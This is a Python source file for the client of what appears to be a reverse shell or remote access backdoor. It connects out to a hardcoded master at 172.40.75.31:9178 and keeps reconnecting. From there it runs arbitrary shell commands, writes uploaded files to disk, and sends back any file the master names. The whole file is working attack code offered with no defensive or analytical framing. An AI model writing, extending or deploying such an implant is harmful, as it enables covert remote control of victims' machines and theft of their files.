import os
import signal
import socket
import struct
import subprocess
import threading
import time

SHAKER = "buuuuuuuhhhh"
SHAKETH = "buuuuhhh"
PORT = 9178
MASTER_IP = "172.40.75.31"

PING_TIMEOUT = 5.0  
WATCHDOG_POLL = 1.0  

def send_packet(sock, prefix, payload_bytes, send_lock=None):
    total_len = len(prefix) + len(payload_bytes)
    header = struct.pack("!I", total_len)
    data = header + prefix + payload_bytes
    if send_lock:
        with send_lock:
            sock.sendall(data)
    else:
        sock.sendall(data)


def recv_exact(sock, num_bytes):
    chunks = []
    bytes_received = 0
    while bytes_received < num_bytes:
        chunk = sock.recv(min(num_bytes - bytes_received, 4096))
        if not chunk:
            return None
        chunks.append(chunk)
        bytes_received += len(chunk)
    return b"".join(chunks)


def recv_packet(sock):
    header = recv_exact(sock, 4)
    if not header:
        return None
    packet_len = struct.unpack("!I", header)[0]
    return recv_exact(sock, packet_len)


def terminate_process(proc):
    if proc is None or proc.poll() is not None:
        return
    try:
        if os.name == "posix":
            os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
        else:
            proc.kill()
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass
    try:
        proc.wait(timeout=2)
    except Exception:
        pass


def run_command_cancellable(command, cancel_event):
    if command.strip().lower().startswith("cd "):
        try:
            _, target_dir = command.split(" ", 1)
            os.chdir(target_dir.strip())
            return f"Directory altered successfully. Current path: {os.getcwd()}"
        except Exception as e:
            return f"Could not do path change: {e}"

    popen_kwargs = {
        "shell": True,
        "stdout": subprocess.PIPE,
        "stderr": subprocess.STDOUT,
        "text": True,
        "cwd": os.getcwd(),
    }
    if os.name == "posix":
        popen_kwargs["start_new_session"] = True
    elif os.name == "nt":
        popen_kwargs["creationflags"] = subprocess.CREATE_NEW_PROCESS_GROUP

    proc = None
    try:
        proc = subprocess.Popen(command, **popen_kwargs)
        result_holder = {"output": None, "error": None}

        def _wait_proc():
            try:
                out, _ = proc.communicate()
                result_holder["output"] = out
            except Exception as exc:
                result_holder["error"] = exc

        waiter = threading.Thread(target=_wait_proc, daemon=True)
        waiter.start()

        # Poll until finished or cancelled
        while waiter.is_alive():
            if cancel_event.is_set():
                terminate_process(proc)
                return None
            waiter.join(timeout=0.2)

        if cancel_event.is_set():
            terminate_process(proc)
            return None

        if result_holder["error"] is not None:
            return f"Execution Error: {result_holder['error']}"

        output = result_holder["output"]
        if not output:
            return "[Command executed with no output]"
        if proc.returncode != 0:
            return f"Command failed with exit status: {proc.returncode}\nOutput received:\n{output}"
        return output

    except Exception as e:
        terminate_process(proc)
        return f"Execution Error: {str(e)}"


def heartbeat_watchdog(sock, send_lock, state_lock, state, cancel_event):
    while not cancel_event.is_set():
        time.sleep(WATCHDOG_POLL)
        if cancel_event.is_set():
            break

        with state_lock:
            elapsed = time.monotonic() - state["last_heard"]

        if elapsed >= PING_TIMEOUT:
            print(f"\n[!] No ping/packet from master for {elapsed:.1f}s. Aborting and reconnecting...")
            cancel_event.set()
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except Exception:
                pass
            try:
                sock.close()
            except Exception:
                pass
            break


def start_nikka():
    while True:
        sock = None
        cancel_event = threading.Event()
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            print(f"Connecting to charleston at {MASTER_IP}:{PORT}...")
            sock.connect((MASTER_IP, PORT))

            # Handshake
            sock.settimeout(5.0)
            sock.sendall(SHAKETH.encode("utf-8"))
            handshake = sock.recv(1024).decode("utf-8", errors="ignore")
            sock.settimeout(None)

            if handshake != SHAKER:
                print("Connected to phony market? Retrying...")
                sock.close()
                time.sleep(2)
                continue

            print("Connection Successful")

            send_lock = threading.Lock()
            state_lock = threading.Lock()
            state = {"last_heard": time.monotonic()}

            watchdog = threading.Thread(
                target=heartbeat_watchdog,
                args=(sock, send_lock, state_lock, state, cancel_event),
                daemon=True,
            )
            watchdog.start()

            # Main loop
            while not cancel_event.is_set():
                payload = recv_packet(sock)
                if cancel_event.is_set():
                    break
                if not payload or len(payload) < 4:
                    break

                # Any valid packet from master counts as proof it's alive
                with state_lock:
                    state["last_heard"] = time.monotonic()

                prefix = payload[:4]
                content = payload[4:]

                if prefix == b"PING":
                    try:
                        send_packet(sock, b"PONG", b"", send_lock=send_lock)
                    except OSError:
                        break

                elif prefix == b"FILE":
                    if len(content) < 2:
                        send_packet(sock, b"ERR_", b"Invalid FILE packet.", send_lock=send_lock)
                        continue
                    fn_len = struct.unpack("!H", content[:2])[0]
                    filename = os.path.basename(content[2 : 2 + fn_len].decode("utf-8"))
                    file_data = content[2 + fn_len :]
                    try:
                        with open(filename, "wb") as f:
                            f.write(file_data)
                        send_packet(
                            sock,
                            b"CMD_",
                            b"Saved file successfully to target disk",
                            send_lock=send_lock,
                        )
                    except Exception as e:
                        send_packet(
                            sock,
                            b"ERR_",
                            f"Disk write failure: {e}".encode("utf-8"),
                            send_lock=send_lock,
                        )

                elif prefix == b"DWNL":
                    target_path = content.decode("utf-8", errors="replace").strip()
                    if not os.path.exists(target_path) or os.path.isdir(target_path):
                        send_packet(
                            sock,
                            b"ERR_",
                            b"Target file path invalid or missing.",
                            send_lock=send_lock,
                        )
                        continue
                    try:
                        filename = os.path.basename(target_path)
                        with open(target_path, "rb") as f:
                            file_data = f.read()
                        fn_bytes = filename.encode("utf-8")
                        meta = struct.pack("!H", len(fn_bytes)) + fn_bytes
                        send_packet(sock, b"FILE", meta + file_data, send_lock=send_lock)
                    except Exception as e:
                        send_packet(
                            sock,
                            b"ERR_",
                            f"Disk access failure: {e}".encode("utf-8"),
                            send_lock=send_lock,
                        )

                elif prefix == b"CMD_":
                    command = content.decode("utf-8", errors="replace")
                    if command.strip().lower() == "exit":
                        cancel_event.set()
                        return

                    print(f"Executing: {command}")
                    output = run_command_cancellable(command, cancel_event)

                    if cancel_event.is_set() or output is None:
                        break

                    try:
                        send_packet(
                            sock,
                            b"CMD_",
                            output.encode("utf-8", errors="replace"),
                            send_lock=send_lock,
                        )
                    except OSError:
                        break

            cancel_event.set()
            print("Connection closed.")
            time.sleep(2)

        except ConnectionResetError:
            cancel_event.set()
            print("Connection reset by Charleston. Reconnecting...")
            time.sleep(2)
        except Exception as e:
            cancel_event.set()
            if "Connection refused" in str(e) or "[Errno 61]" in str(e):
                print("Charleston not opened. Retrying...")
            else:
                print(f"{e}. Retrying...")
            time.sleep(2)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass


if __name__ == "__main__":
    start_nikka()